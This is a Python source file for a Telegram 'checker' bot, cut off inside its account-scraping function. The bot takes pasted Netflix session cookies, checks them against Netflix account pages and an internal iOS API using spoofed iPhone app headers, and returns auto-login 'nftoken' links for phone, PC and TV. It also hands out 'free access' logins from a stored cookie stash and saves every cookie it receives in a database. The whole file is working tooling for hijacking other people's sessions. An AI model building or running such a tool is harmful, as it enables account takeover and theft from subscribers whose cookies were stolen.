import os
import asyncio
import logging
import re
from typing import Dict, Optional, Tuple, List
import time
from threading import Thread
import sys
import json
import codecs
import requests
import html
import random
import sqlite3
from flask import Flask
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    MessageHandler,
    filters,
    ContextTypes,
    CallbackQueryHandler,
)
# --- IMPORTACIÓN NUEVA PARA LA MAGIA DE TV ---
from playwright.async_api import async_playwright

# --- CONFIGURACIÓN DE BASE DE DATOS ---
DB_FILE = "cookies_bot.db"
CREATOR_ID = 8917082484  # TU ID AQUÍ

def init_db():
    """Inicializa la base de datos si no existe."""
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()

    # Tabla original de cuentas
    c.execute('''CREATE TABLE IF NOT EXISTS accounts
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  netflix_id TEXT UNIQUE,
                  secure_netflix_id TEXT,
                  cookie_header TEXT,
                  status TEXT DEFAULT 'Pending',
                  last_checked TIMESTAMP DEFAULT CURRENT_TIMESTAMP)''')

    # Tabla de uso diario de créditos
    c.execute('''CREATE TABLE IF NOT EXISTS daily_usage
                 (user_id INTEGER PRIMARY KEY,
                  date TEXT,
                  credits_used INTEGER DEFAULT 0)''')

    # Tabla de advertencias por spam
    c.execute('''CREATE TABLE IF NOT EXISTS spam_warnings
                 (user_id INTEGER PRIMARY KEY,
                  warning_count INTEGER DEFAULT 0,
                  is_banned_until TEXT)''')

    conn.commit()
    conn.close()

def save_cookie_to_db(netflix_id, secure_id, cookie_text):
    """Guarda o actualiza una cookie en la BD"""
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    try:
        c.execute("INSERT INTO accounts (netflix_id, secure_netflix_id, cookie_header, status) VALUES (?, ?, ?, 'Active')",
                  (netflix_id, secure_id, cookie_text))
    except sqlite3.IntegrityError:
        c.execute("UPDATE accounts SET cookie_header=?, status='Active' WHERE netflix_id=?",
                  (cookie_text, netflix_id))
    conn.commit()
    conn.close()

def get_all_accounts_from_db():
    """Obtiene todas las cuentas guardadas para la web"""
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    c.execute("SELECT id, netflix_id, status FROM accounts")
    rows = c.fetchall()
    conn.close()
    return rows

# --- GESTIÓN DE CRÉDITOS DIARIOS ---
def get_user_credits(user_id):
    import datetime
    today = datetime.datetime.now().strftime("%Y-%m-%d")
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    c.execute("SELECT credits_used FROM daily_usage WHERE user_id=? AND date=?", (user_id, today))
    row = c.fetchone()
    if row:
        conn.close()
        return row[0]
    else:
        c.execute("INSERT INTO daily_usage (user_id, date, credits_used) VALUES (?, ?, 0)", (user_id, today))
        conn.commit()
        conn.close()
        return 0

def increment_credit_usage(user_id):
    import datetime
    today = datetime.datetime.now().strftime("%Y-%m-%d")
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    c.execute("UPDATE daily_usage SET credits_used = credits_used + 1 WHERE user_id=? AND date=?", (user_id, today))
    conn.commit()
    conn.close()

# --- GESTIÓN DE SPAM Y BANEOS ---
user_last_message_time = {}
USER_SPAM_LIMIT_SECONDS = 5 # Tiempo mínimo entre mensajes para contar como spam

def check_spam(user_id):
    current_time = time.time()
    last_time = user_last_message_time.get(user_id, 0)
    if current_time - last_time < USER_SPAM_LIMIT_SECONDS:
        return True
    return False

def update_spam_status(user_id):
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    c.execute("SELECT warning_count, is_banned_until FROM spam_warnings WHERE user_id=?", (user_id,))
    row = c.fetchone()

    warnings = row[0] if row else 0
    ban_until = row[1] if row else None

    if ban_until:
        ban_timestamp = float(ban_until)
        if time.time() < ban_timestamp:
            conn.close()
            return "banned"
        else:
            c.execute("UPDATE spam_warnings SET warning_count=0, is_banned_until=NULL WHERE user_id=?", (user_id,))
            conn.commit()

    warnings += 1
    if warnings >= 3:
        ban_until = str(time.time() + 1800) # 30 minutos
        c.execute("UPDATE OR IGNORE spam_warnings SET warning_count=?, is_banned_until=? WHERE user_id=?", (warnings, ban_until, user_id))
        if c.rowcount == 0:
             c.execute("INSERT INTO spam_warnings (user_id, warning_count, is_banned_until) VALUES (?, ?, ?)", (user_id, warnings, ban_until))
    else:
        c.execute("UPDATE OR IGNORE spam_warnings SET warning_count=? WHERE user_id=?", (warnings, user_id))
        if c.rowcount == 0:
             c.execute("INSERT INTO spam_warnings (user_id, warning_count) VALUES (?, ?)", (user_id, warnings))

    conn.commit()
    conn.close()

    if warnings >= 3:
        return "banned"
    elif warnings > 0:
        return f"⚠️ Advertencia {warnings}/3. Si sigues así, te bloquearé 30 min."
    return "ok"

def record_message_time(user_id):
    user_last_message_time[user_id] = time.time()

BOT_TOKEN = os.environ.get("BOT_TOKEN")
PORT = int(os.environ.get("PORT", 10000))

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

app_flask = Flask(__name__)
application = None

init_db()

# --- CONFIGURACIÓN DE TEXTO Y MENÚS ---

START_TEXT = (
    "╔══════════════════════════════╗\n"
    "║   🎬  C H E C K E R  B O T  🎬 ║\n"
    "╚══════════════════════════════╝\n\n"
    "Comandos disponibles:\n\n"
    "• /nft — Generación de tokens para Netflix\n\n"
    "• /nftv+codigo — 🍿 Para conectar Tú Tv\n\n"
    "NOTA: USALO CON RESPONSABILIDAD, NO HACER MAL USO.\n\n"
    "Bot by: @AXELMOLINA123345"
)

HELP_TEXT = (
    "How it works:\n"
    "• Use /start then paste cookies.\n"
    "• Bot validates cookies using Netflix api.\n"
    "• If valid, bot converts it into a session login link (phone | pc | tv)\n"
    "• Cookies are automatically saved to your personal list."
)

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    # Filtro de privacidad estricto para el comando /start
    if update.effective_chat and update.effective_chat.type == "private" and update.effective_user.id != CREATOR_ID:
        return

    # Menú de botones solicitado:
    # 1. Acceso gratuito
    # 2. Ver Información
    # 3. Comprobar Cookies Personales
    # 4. Soporte

    keyboard = [
        [InlineKeyboardButton("🔒Acceso gratuito", callback_data='free_access')],
        [InlineKeyboardButton("🔎Comprobar Cookies Personales", callback_data='check_personal')],
        [InlineKeyboardButton("📋 Ver Info", callback_data='info')],
        [InlineKeyboardButton("🛒Soporte", url='t.me/AXELMOLINA123345')]
    ]

    reply_markup = InlineKeyboardMarkup(keyboard)

    try:
        logger.info(f"📱 /start from {update.effective_user.id}")
        await update.message.reply_text(START_TEXT, parse_mode="Markdown", reply_markup=reply_markup)
    except Exception as e:
        logger.error(f"Error in start: {e}")

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    # --- BOTÓN PRINCIPAL: INFO ---
    if query.data == 'info':
        await query.edit_message_text("ℹ️ Este bot verifica cookies de Netflix y te da acceso directo.")

    # --- BOTÓN PRINCIPAL: ACCESO GRATUITO ---
    elif query.data == 'free_access':
        sub_keyboard = [
            [InlineKeyboardButton("📱Inicio de sesión en Netflix por teléfono", callback_data='access_phone')],
            [InlineKeyboardButton("🖥Inicio de sesión en Netflix por PC", callback_data='access_pc')],
            [InlineKeyboardButton("📺Inicio de sesión en Netflix por TV", callback_data='access_tv')],
            [InlineKeyboardButton("⬅️ Volver", callback_data='back_to_main')]
        ]
        reply_markup = InlineKeyboardMarkup(sub_keyboard)
        await query.edit_message_text(
            "╔══════════════════════════╗\n"
            "║   🔒 ACCESO GRATUITO     ║\n"
            "╚══════════════════════════╝\n\n"
            "Selecciona tu dispositivo:",
            parse_mode="Markdown",
            reply_markup=reply_markup
        )

    # --- BOTÓN PRINCIPAL: COMPROBAR COOKIES PERSONALES ---
    elif query.data == 'check_personal':
        back_keyboard = [[InlineKeyboardButton("⬅️ Volver", callback_data='back_to_main')]]
        await query.edit_message_text(
            "╔══════════════════════════╗\n"
            "║   🔎 COMPROBADOR PERSONAL\n"
            "╚══════════════════════════╝\n\n"
            "ENVIAME TÚ COOKIE DE NETFLIX PARA COMPROBAR TÚ CUENTA Y DARTE ACCESO.\n\n"
            "NOTA: 🚫NO ME HAGO RESPONDABLE DEL MAL USO\n\n"
            "TE DARÉ NFTOKEN: 📱PHONE, 💻PC, 📺TV.",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(back_keyboard)
        )

    # --- VOLVER AL MENÚ PRINCIPAL ---
    elif query.data == 'back_to_main':
        main_keyboard = [
            [InlineKeyboardButton("🔒Acceso gratuito", callback_data='free_access')],
            [InlineKeyboardButton("🔎Comprobar Cookies Personales", callback_data='check_personal')],
            [InlineKeyboardButton("📋 Ver Info", callback_data='info')],
            [InlineKeyboardButton("🛒Soporte", url='t.me/AXELMOLINA123345')]
        ]
        reply_markup = InlineKeyboardMarkup(main_keyboard)
        await query.edit_message_text(START_TEXT, parse_mode="Markdown", reply_markup=reply_markup)

    # --- SUBMENÚ: PHONE ---
    elif query.data == 'access_phone':
        raw_cookies = _load_internal_cookies()
        if not raw_cookies:
            await query.edit_message_text("❌ No se encontró el archivo de cookies internas.")
            return

        msg = await query.edit_message_text("🔎 Verificando cookie interna para Phone...")
        loop = asyncio.get_running_loop()

        cookie_header = _build_cookie_header(raw_cookies)
        if not cookie_header:
            await msg.edit_text("❌ Error parseando las cookies internas.")
            return

        ok, detail, nftoken = await loop.run_in_executor(None, _generate_nftoken, cookie_header)

        if ok and nftoken:
            acct = await loop.run_in_executor(None, _check_netflix_cookie, cookie_header)
            phone_link = f"https://www.netflix.com/unsupported?nftoken={nftoken}"

            caption_text = (
                "<b>✅ Cookie Interna Válida (Respaldo)</b>\n\n"
                "<b>Detalles de la cuenta:</b>\n"
                f"• Nombre: {html.escape(str(acct.get('name','Desconocido')))}\n"
                f"• Plan: {html.escape(str(acct.get('plan','Desconocido')))}\n"
                f"• Perfiles: {html.escape(str(acct.get('profiles','Desconocido')))}\n"
                f"• País: {html.escape(str(acct.get('country','Desconocido')))}\n"
                f"• Correo: {html.escape(str(acct.get('email','Desconocido')))}\n\n"
                "<b>Enlace de acceso:</b>\n"
                f"📱 Phone: <a href=\"{phone_link}\">Abrir enlace</a>\n\n"
                "🍿<b>QUÉ LO DISFRUTES MUCHO! 😎</b>"
            )

            try:
                # AQUÍ ENVIAMOS LA IMAGEN DIRECTAMENTE CON EL TEXTO COMO LEYENDA
                await context.bot.send_photo(
                    chat_id=msg.chat_id,
                    photo="https://i.imgur.com/y86wTwb.png", # URL directa corregida
                    caption=caption_text,
                    parse_mode="HTML",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("⬅️ Volver", callback_data='back_to_main')]
                    ])
                )
                await msg.delete()
            except Exception as e:
                logger.error(f"Error sending photo: {e}")
                await msg.edit_text(caption_text, parse_mode="HTML")

        else:
            await msg.edit_text(f"❌ La cookie interna expiró o es inválida: {detail}")


    # --- SUBMENÚ: PC ---
    elif query.data == 'access_pc':
        raw_cookies = _load_internal_cookies()
        if not raw_cookies:
            await query.edit_message_text("❌ No se encontró el archivo de cookies internas.")
            return

        msg = await query.edit_message_text("🔎 Verificando cookie interna para PC...")
        loop = asyncio.get_running_loop()

        cookie_header = _build_cookie_header(raw_cookies)
        if not cookie_header:
            await msg.edit_text("❌ Error parseando las cookies internas.")
            return

        ok, detail, nftoken = await loop.run_in_executor(None, _generate_nftoken, cookie_header)

        if ok and nftoken:
            acct = await loop.run_in_executor(None, _check_netflix_cookie, cookie_header)
            desktop_link = f"https://www.netflix.com/browse?nftoken={nftoken}"

            caption_text = (
                "<b>✅ Cookie Interna Válida (Respaldo)</b>\n\n"
                "<b>Detalles de la cuenta:</b>\n"
                f"• Nombre: {html.escape(str(acct.get('name','Desconocido')))}\n"
                f"• Plan: {html.escape(str(acct.get('plan','Desconocido')))}\n"
                f"• Perfiles: {html.escape(str(acct.get('profiles','Desconocido')))}\n"
                f"• País: {html.escape(str(acct.get('country','Desconocido')))}\n"
                f"• Correo: {html.escape(str(acct.get('email','Desconocido')))}\n\n"
                "<b>Enlace de acceso:</b>\n"
                f"💻 PC: <a href=\"{desktop_link}\">Abrir enlace</a>\n\n"
                "🍿<b>QUÉ LO DISFRUTES MUCHO! 😎</b>"
            )

            try:
                await context.bot.send_photo(
                    chat_id=msg.chat_id,
                    photo="https://i.imgur.com/y86wTwb.png",
                    caption=caption_text,
                    parse_mode="HTML",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("⬅️ Volver", callback_data='back_to_main')]
                    ])
                )
                await msg.delete()
            except Exception as e:
                logger.error(f"Error sending photo PC: {e}")
                await msg.edit_text(caption_text, parse_mode="HTML")

        else:
            await msg.edit_text(f"❌ La cookie interna expiró o es inválida: {detail}")

    # --- PLACEHOLDER TV ---
    elif query.data == 'access_tv':
        await query.edit_message_text("📺 Función TV pendiente de desarrollo.")

    # --- SOPORTE ---
    elif query.data == 'support':
        await query.edit_message_text("🤝 Soporte: @AXELMOLINA123345")

    # --- INTERNAL CHECK (Tu botón original si aún lo usas) ---
    elif query.data == 'internal_check':
         raw_cookies = _load_internal_cookies()
         if not raw_cookies:
             await query.edit_message_text("❌ No se encontró el archivo de cookies internas.")
             return
         msg = await query.edit_message_text("🔎 Usando cookie interna de respaldo...")
         loop = asyncio.get_running_loop()
         cookie_header = _build_cookie_header(raw_cookies)
         if not cookie_header:
             await msg.edit_text("❌ Error parseando las cookies internas.")
             return
         ok, detail, nftoken = await loop.run_in_executor(None, _generate_nftoken, cookie_header)
         if ok and nftoken:
             acct = await loop.run_in_executor(None, _check_netflix_cookie, cookie_header)
             phone_link = f"https://www.netflix.com/unsupported?nftoken={nftoken}"
             desktop_link = f"https://www.netflix.com/browse?nftoken={nftoken}"

             text_out = f"✅ Token generado.\nPhone: {phone_link}\nPC: {desktop_link}"
             await msg.edit_text(text_out, parse_mode="HTML")
         else:
             await msg.edit_text(f"❌ La cookie interna expiró o es inválida: {detail}")

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("Cómo funciona", callback_data='help_info')]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    try:
        logger.info(f"❓ /help from {update.effective_user.id}")
        await update.message.reply_text(HELP_TEXT, reply_markup=reply_markup)
    except Exception as e:
        logger.error(f"Error in help: {e}")

async def handle_cookie_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if not update.message:
            return

        user_id = update.effective_user.id

        # 1. Verificar Spam PRIMERO (Aplica a todos: Grupo y Privado)
        record_message_time(user_id)
        if check_spam(user_id):
            status = update_spam_status(user_id)
            if status == "banned":
                await update.message.reply_text("🔇 Spam detectado. Silenciado por 30 minutos.")
                return
            elif status.startswith("⚠️"):
                await update.message.reply_text(status)

        # 2. Verificar Privacidad (Filtro Sordo)
        # Si el chat es privado Y el usuario NO es el CREADOR configurado arriba -> Se hace el sordo.
        if update.effective_chat and update.effective_chat.type == "private" and user_id != CREATOR_ID:
            # 'return' sin enviar nada hace que el bot sea completamente sordo a ese usuario.
            return

        # 3. Verificar Créditos (Solo si pasó los filtros anteriores)
        used = get_user_credits(user_id)
        if used >= 10:
            await update.message.reply_text("🛑 Tienes 0 créditos restantes hoy. Vuelve mañana.")
            return

        cookie_input = (update.message.text or "").strip()
        logger.info(f"📨 Message from {user_id}: {len(cookie_input)} chars")

        if not cookie_input:
            await update.message.reply_text("Please paste your cookies.")
            return

        cookie_header = _build_cookie_header(cookie_input)
        if not cookie_header:
            await update.message.reply_text(
                "❌ Could not parse cookies.\n\n"
                "Paste in one of these formats:\n"
                "• Full `Cookie:` header line\n"
                "• Netscape format (.txt cookie file) - **both tab and space delimited**\n"
                "• JSON array format\n"
                "• Key=Value pairs (NetflixId=..., SecureNetflixId=..., ...)\n\n"
                "Then send again."
            )
            return

        preview = _safe_preview_cookie_keys(cookie_header)
        msg = await update.message.reply_text(
            f"🔎 Comprobando las cookies de Netflix...\n"
            f"Tokens encontrados: {preview}",
            parse_mode="Markdown"
        )

        loop = asyncio.get_running_loop()
        ok, detail, nftoken = await loop.run_in_executor(None, _generate_nftoken, cookie_header)

        if not ok:
            await msg.edit_text(f"❌ {detail}")
            return

        acct = await loop.run_in_executor(None, _check_netflix_cookie, cookie_header)
        phone_link = f"https://www.netflix.com/unsupported?nftoken={nftoken}"
        desktop_link = f"https://www.netflix.com/browse?nftoken={nftoken}"
        tv_link = f"https://www.netflix.com/tv8?nftoken={nftoken}"

        acct_html = (
            "<b>✅ Cookie Válida!</b>\n\n"
            "<b>Detalles de la cuenta:</b>\n"
            f"• Nombre: {html.escape(str(acct.get('name','Desconocido')))}\n"
            f"• Plan: {html.escape(str(acct.get('plan','Desconocido')))}\n"
            f"• Perfiles: {html.escape(str(acct.get('profiles','Desconocido')))}\n"
            f"• País: {html.escape(str(acct.get('country','Desconocido')))}\n"
            f"• Correo: {html.escape(str(acct.get('email','Desconocido')))}\n\n"
            "<b>Enlaces de acceso:</b>\n"
            f"📱 Phone: <a href=\"{phone_link}\">Abrir enlace</a>\n"
            f"🖥️ PC: <a href=\"{desktop_link}\">Abrir enlace</a>\n"
            f"📺 TV: <a href=\"{tv_link}\">Abrir enlace</a>\n\n"
            "🍿<b>QUÉ LO DISFRUTES MUCHO! 😎</b>"
        )
        try:
            # Enviamos la foto con el texto como caption
            await context.bot.send_photo(
                chat_id=update.message.chat_id,
                photo="https://i.imgur.com/y86wTwb.png", 
                caption=acct_html,
                parse_mode="HTML"
            )
            # Opcional: Borrar el mensaje de "Comprobando..." para que no quede basura
            await msg.delete()
        except Exception as e:
            logger.error(f"Error sending photo in personal check: {e}")
            # Si falla, fallback al texto normal
            await msg.edit_text(acct_html, parse_mode="HTML")

        # Guardar en BD
        netflix_id = _extract_netflix_id_from_cookie_header(cookie_header)
        secure_id = ""
        for token in cookie_header.split(";"):
            token = token.strip()
            if not token or "=" not in token: continue
            k, v = token.split("=", 1)
            if k.strip().lower() == "securenetflixid":
                secure_id = v.strip()

        save_cookie_to_db(netflix_id, secure_id, cookie_header)
        increment_credit_usage(user_id)

    except Exception as e:
        logger.error(f"Error in handle_cookie_text: {e}")
        if update.message:
            await update.message.reply_text(f"❌ Error interno: {str(e)}")

# --- FUNCIONES AUXILIARES ---

NETFLIX_COOKIE_NAMES = {
    'netflixid', 'securenetflixid', 'netflixcookies', '__secure-netflixcookies',
    'nfvdid', 'flwssn', 'OptanonConsent', 'dsca', 'memclid', 'profilesNewSession',
    'cL', 'netflix-sans-normal-3-loaded', 'netflix-sans-bold-3-loaded',
    'pas', 'OptanonAlertBoxClosed', 'hasSeenCookieDisclosure'
}

COOKIE_NAME_RE = re.compile(
    r"(?i)\b(netflixid|securenetflixid|netflixcookies|__secure-netflixcookies|"
    r"nfvdid|flwssn|OptanonConsent|dsca|memclid|profilesNewSession|cL|"
    r"netflix-sans-normal-3-loaded|netflix-sans-bold-3-loaded|pas|"
    r"OptanonAlertBoxClosed|hasSeenCookieDisclosure)\b"
)

COOKIE_KV_RE = re.compile(r"^([A-Za-z0-9_\-]+)\s*=\s*(.+?)$", re.DOTALL)


def _is_json_cookie(text: str) -> bool:
    text = text.strip()
    if not (text.startswith('[') and text.endswith(']')):
        return False
    try:
        json.loads(text)
        return True
    except:
        return False


def _is_netscape_cookie(text: str) -> bool:
    lines = text.strip().split('\n')
    if len(lines) < 1:
        return False
    for line in lines:
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        if '\t' in line:
            parts = line.split('\t')
            if len(parts) >= 7:
                return True
        else:
            parts = line.split()
            if len(parts) >= 7:
                domain = parts[0]
                flag = parts[1]
                path = parts[2]
                secure = parts[3]
                try:
                    expiration = int(parts[4])
                    name = parts[5]
                    if domain.startswith('.') and flag in ['TRUE', 'FALSE'] and path == '/' and secure in ['TRUE', 'FALSE']:
                        return True
                except (ValueError, IndexError):
                    continue
    return False


def _looks_like_cookie_header(text: str) -> bool:
    t = text.strip().lower()
    return t.startswith("cookie:") or (";" in text and "=" in text)


def _extract_json_cookies(json_str: str) -> Dict[str, str]:
    try:
        cookies_array = json.loads(json_str)
        kv: Dict[str, str] = {}
        if isinstance(cookies_array, list):
            for cookie_obj in cookies_array:
                if isinstance(cookie_obj, dict):
                    name = cookie_obj.get('name', '')
                    value = cookie_obj.get('value', '')
                    if name and value:
                        kv[name] = value
        return kv
    except Exception as e:
        logger.error(f"Error parsing JSON cookies: {e}")
        return {}


def _extract_netscape_cookies(netscape_str: str) -> Dict[str, str]:
    kv: Dict[str, str] = {}
    lines = netscape_str.strip().split('\n')
    for line in lines:
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        if '\t' in line:
            parts = line.split('\t')
        else:
            parts = line.split()

        if len(parts) >= 7:
            try:
                if '\t' in line:
                    domain = parts[0]; flag = parts[1]; path = parts[2]; secure = parts[3]; expiration = parts[4]; name = parts[5]; value = parts[6]
                else:
                    domain = parts[0]; flag = parts[1]; path = parts[2]; secure = parts[3]
                    try: expiration = int(parts[4])
                    except ValueError: continue
                    name = parts[5]
                    match = re.match(r'^(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(\S+)\s+(.+)$', line)
                    if match: value = match.group(7).strip()
                    else: value = ' '.join(parts[6:])

                if name and value:
                    kv[name] = value
            except (ValueError, IndexError):
                continue
    return kv


def _extract_cookie_kv_pairs(text: str) -> Dict[str, str]:
    cleaned = re.sub(r"(?i)^\s*cookie\s*:\s*", "", text).strip()
    if ";" in cleaned:
        parts = [p.strip() for p in cleaned.split(";") if p.strip()]
    elif "\n" in cleaned:
        parts = [p.strip() for p in cleaned.splitlines() if p.strip()]
    else:
        parts = [cleaned]

    kv: Dict[str, str] = {}
    for part in parts:
        m = COOKIE_KV_RE.match(part)
        if m:
            k = m.group(1).strip()
            v = m.group(2).strip()
            if v.startswith('"') and v.endswith('"'):
                v = v[1:-1]
            kv[k] = v
    return kv


def _build_cookie_header(cookie_input: str) -> Optional[str]:
    logger.info("Attempting to parse cookies...")
    if _is_json_cookie(cookie_input):
        logger.info("Detected JSON cookie format")
        kv = _extract_json_cookies(cookie_input)
        if kv:
            return "; ".join([f"{k}={v}" for k, v in kv.items()])

    if _is_netscape_cookie(cookie_input):
        logger.info("Detected Netscape cookie format")
        kv = _extract_netscape_cookies(cookie_input)
        if kv:
            result = "; ".join([f"{k}={v}" for k, v in kv.items()])
            logger.info(f"Successfully parsed {len(kv)} cookies from Netscape format")
            return result

    if _looks_like_cookie_header(cookie_input):
        logger.info("Detected Cookie header or key=value format")
        cleaned = re.sub(r"(?i)^\s*cookie\s*:\s*", "", cookie_input).strip()
        if "=" in cleaned and ";" not in cleaned:
             kv = _extract_cookie_kv_pairs(cleaned)
             if kv:
                 return "; ".join([f"{k}={v}" for k, v in kv.items()])
        return cleaned

    logger.info("Attempting to parse as raw key=value pairs")
    kv = _extract_cookie_kv_pairs(cookie_input)
    if kv:
        return "; ".join([f"{k}={v}" for k, v in kv.items()])

    logger.warning("Could not parse cookies in any format")
    return None


def _safe_preview_cookie_keys(cookie_header: str) -> str:
    names = []
    for token in cookie_header.split(";"):
        token = token.strip()
        if "=" in token:
            k = token.split("=", 1)[0].strip()
            names.append(k)
    names = [n for n in names if n]
    return ", ".join(names[:8]) + ("…" if len(names) > 8 else "")

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

NFTOKEN_HEADERS = {
    "User-Agent": "Argo/16.1.0 (iPhone; iOS 16.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "16.1.0",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "16.1.0",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "16.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "UTC",
    "Content-Type": "application/json",
    "Accept": "*/*",
}

SAFARI_USER_AGENT = "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1"

def _extract_netflix_id_from_cookie_header(cookie_header: str) -> Optional[str]:
    for token in cookie_header.split(";"):
        token = token.strip()
        if not token or "=" not in token:
            continue
        k, v = token.split("=", 1)
        if k.strip().lower() == "netflixid":
            return v.strip()
    return None

def _generate_nftoken(cookie_header: str, timeout_s: int = 20) -> Tuple[bool, str, Optional[str]]:
    netflix_id = _extract_netflix_id_from_cookie_header(cookie_header)
    if not netflix_id:
        return False, "Invalid or expired cookie. NetflixId not found.", None

    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"

    try:
        r = requests.get(
            NFTOKEN_API_URL,
            params=NFTOKEN_QUERY_PARAMS,
            headers=headers,
            timeout=timeout_s,
            verify=False,
        )
        r.raise_for_status()
        data = r.json()

        td = ((((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
        nftoken = td.get("token")

        if not nftoken:
            return False, "Invalid or expired cookie. Token generation failed.", None

        return True, "Token API returned a valid nftoken.", nftoken
    except Exception as e:
        logger.error(f"Error generating nftoken: {e}")
        return False, "Invalid or expired cookie.", None

def _scrub_text(text: str) -> str:
    if not text:
        return "Unknown"
    return str(text)

def decode_text(value):
    if value is None:
        return "Unknown"
    value = str(value)
    try:
        value = codecs.decode(value, "unicode_escape")
    except Exception:
        pass
    value = html.unescape(value)
    value = re.sub(r'\\x([0-9A-Fa-f]{2})',
                   lambda m: bytes.fromhex(m.group(1)).decode('latin1'),
                   value)
    return value.strip()

def _check_netflix_cookie(cookie_header: str, timeout_s: int = 25) -> Dict[str, str]:
    cookie_dict: Dict[str, str] = {}
    for token in cookie_header.split(";"):
        token = token.strip()
        if not token or "=" not in token:
            continue
        k, v = token.split("=", 1)
        cookie_dict[k.strip()] = v.strip()

    if not cookie_dict.get("NetflixId"):
        return {"ok": False, "reason": "No NetflixId found in cookies"}

    session = requests.Session()
    session.cookies.update(cookie_dict)

    headers = {
        "User-Agent": SAFARI_USER_AGENT,
        "Accept": "text/html,application/xhtml+xml",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate",
    }

    urls = [
        "https://www.netflix.com/YourAccount",
        "https://www.netflix.com/account",
        "https://www.netflix.com/account/membership",
    ]

    txt = ""
    resp = None

    for url in urls:
        try:
            r = session.get(url, headers=headers, timeout=timeout_s, allow_redirects=True, verify=False)
            if r.status_code == 200 and r.text:
                if "accountOwnerName" in r.text or "firstName" in r.text or "membershipStatus" in r.text:
                    resp = r
                    txt = r.text
                    break
        except Exception:
            continue

    if not resp or resp.status_code != 200:
        return {"ok": False, "reason": f"HTTP {resp.status_code if resp else 'error'} - No account data found"}

    if ("login" in (resp.url or "").lower()) or ("signin" in (resp.url or "").lower()):
        return {"ok": False, "reason": "Redirected to login"}

    def find(pattern: str) -> Optional[str]:
        m = re.search(pattern, txt)
